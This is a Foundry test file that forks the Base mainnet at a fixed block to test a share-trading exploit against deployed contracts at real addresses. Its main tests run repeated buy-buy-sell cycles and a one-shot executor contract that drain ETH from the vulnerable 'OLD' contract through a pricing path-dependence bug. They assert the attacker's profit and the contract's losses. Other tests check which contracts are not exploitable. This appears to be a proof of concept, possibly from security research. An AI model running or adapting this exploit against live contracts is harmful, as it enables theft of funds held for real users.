// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
import "forge-std/Test.sol";
import {ChainchatExecutor} from "../src/ChainchatExecutor.sol";

interface IChannelShares {
    function getPrice(uint256,uint256) external view returns (uint256);
    function getBuyPriceAfterFee(uint256,uint256) external view returns (uint256);
    function getSellPriceAfterFee(uint256,uint256) external view returns (uint256);
    function channelTotalSupply(uint256) external view returns (uint256);
    function userBalance(uint256,address) external view returns (uint256);
    function buyShares(uint256,uint256) external payable;
    function sellShares(uint256,uint256) external payable;
}

contract ChainchatLiveTest is Test {
    uint256 constant PIN = 73560201;
    IChannelShares constant OLD = IChannelShares(0x7b4bc828F63E7CA723c1365aF824d002049E5e74);
    IChannelShares constant MAIN = IChannelShares(0xbC98176DC471CB67Dc19fA4558104f034D8965Fa);
    IChannelShares constant OLD3 = IChannelShares(0x3B30976ce84D755d3CE689d63B6715612b33452f);
    address attacker = address(0xBEEF);

    function setUp() public {
        vm.createSelectFork(vm.envString("BASE_RPC_URL"), PIN);
        require(block.chainid == 8453, "chain");
        require(block.number == PIN, "pin");
        vm.deal(attacker, 10 ether);
    }

    function test_dossier15Cycles() public {
        uint256 cid = 1;
        require(OLD.channelTotalSupply(cid) == 1, "supply");
        uint256 startAttacker = attacker.balance;
        uint256 startContract = address(OLD).balance;
        uint256 cycles;
        for (uint256 i; i < 20; ++i) {
            if (address(OLD).balance < 0.0004 ether) break;
            uint256 cost = OLD.getBuyPriceAfterFee(cid, 1);
            vm.prank(attacker); OLD.buyShares{value: cost}(cid, 1);
            cost = OLD.getBuyPriceAfterFee(cid, 1);
            vm.prank(attacker); OLD.buyShares{value: cost}(cid, 1);
            vm.prank(attacker); OLD.sellShares(cid, 2);
            cycles++;
        }
        emit log_named_uint("15cycle_count", cycles);
        emit log_named_uint("15cycle_profit_wei", attacker.balance - startAttacker);
        emit log_named_uint("15cycle_contract_loss_wei", startContract - address(OLD).balance);
        emit log_named_uint("15cycle_residual_wei", address(OLD).balance);
        assertEq(cycles, 15);
        assertEq(attacker.balance - startAttacker, 4500000000000000);
    }

    function test_optimized_atomic() public {
        uint256 startAttacker = attacker.balance;
        uint256 startContract = address(OLD).balance;
        vm.prank(attacker);
        ChainchatExecutor ex = new ChainchatExecutor();
        emit log_named_uint("supply_before", OLD.channelTotalSupply(1));
        // working capital 0.006 ETH; contract also supplies its own balance during sell
        vm.prank(attacker);
        ex.executeOptimal{value: 0.006 ether}(1);
        uint256 profit = attacker.balance - startAttacker;
        uint256 contractLoss = startContract - address(OLD).balance;
        emit log_named_uint("opt_profit_wei", profit);
        emit log_named_uint("opt_contract_loss_wei", contractLoss);
        emit log_named_uint("opt_residual_wei", address(OLD).balance);
        emit log_named_uint("opt_supply_after", OLD.channelTotalSupply(1));
        emit log_named_uint("opt_attacker_shares", OLD.userBalance(1, attacker));
        emit log_named_uint("opt_executor_bal", address(ex).balance);
        assertGt(profit, 0.0045 ether);
        assertEq(OLD.channelTotalSupply(1), 1);
        assertEq(OLD.userBalance(1, attacker), 0);
        assertEq(address(ex).balance, 0);
    }

    function test_negative_singleBuyTwoThenSell() public {
        uint256 cid = 1;
        uint256 startA = attacker.balance;
        uint256 cost = OLD.getBuyPriceAfterFee(cid, 2);
        vm.prank(attacker); OLD.buyShares{value: cost}(cid, 2);
        emit log_named_uint("single_buy_cost", startA - attacker.balance);
        vm.prank(attacker); OLD.sellShares(cid, 2);
        emit log_named_int("single_buy_roundtrip_pnl", int256(attacker.balance) - int256(startA));
        assertLt(attacker.balance, startA);
    }

    function test_negative_mainRoundTrip() public {
        uint256 cid = 1;
        uint256 startA = attacker.balance;
        uint256 cost = MAIN.getBuyPriceAfterFee(cid, 1);
        vm.prank(attacker); MAIN.buyShares{value: cost}(cid, 1);
        vm.prank(attacker); MAIN.sellShares(cid, 1);
        emit log_named_int("main_roundtrip_pnl", int256(attacker.balance) - int256(startA));
        assertLe(attacker.balance, startA);
    }

    function test_negative_old3Insolvent() public {
        emit log_named_uint("old3_balance", address(OLD3).balance);
        vm.prank(attacker);
        vm.expectRevert();
        OLD3.sellShares(7, 1);
    }

    function test_knownPositivePathDependence() public {
        assertGt(OLD.getPrice(1,2), OLD.getPrice(1,1) + OLD.getPrice(2,1));
        assertEq(MAIN.getPrice(1,2), MAIN.getPrice(1,1) + MAIN.getPrice(2,1));
        emit log_named_uint("old_getPrice_1_2", OLD.getPrice(1,2));
        emit log_named_uint("old_sum_singles", OLD.getPrice(1,1) + OLD.getPrice(2,1));
    }
}

import {ChainchatAtom} from "../src/ChainchatAtom.sol";
contract ChainchatAtomTest is Test {
    uint256 constant PIN = 73560201;
    IChannelShares constant OLD = IChannelShares(0x7b4bc828F63E7CA723c1365aF824d002049E5e74);
    address attacker = address(0xBEEF);
    function setUp() public { vm.createSelectFork(vm.envString("BASE_RPC_URL"), PIN); vm.deal(attacker, 1 ether); }
    function test_constructor_min_capital() public {
        uint256 startA = attacker.balance;
        uint256 startC = address(OLD).balance;
        vm.prank(attacker);
        ChainchatAtom atom = new ChainchatAtom{value: 0.003529166666666665 ether}();
        uint256 netProfit = attacker.balance - startA;
        emit log_named_uint("atom_net_profit_wei", netProfit);
        emit log_named_uint("atom_contract_loss_wei", startC - address(OLD).balance);
        emit log_named_uint("atom_residual_wei", address(OLD).balance);
        emit log_named_uint("atom_supply", OLD.channelTotalSupply(1));
        emit log_named_uint("atom_bal", address(atom).balance);
        assertGt(netProfit, 0.0049 ether);
        assertEq(address(atom).balance, 0);
    }
}
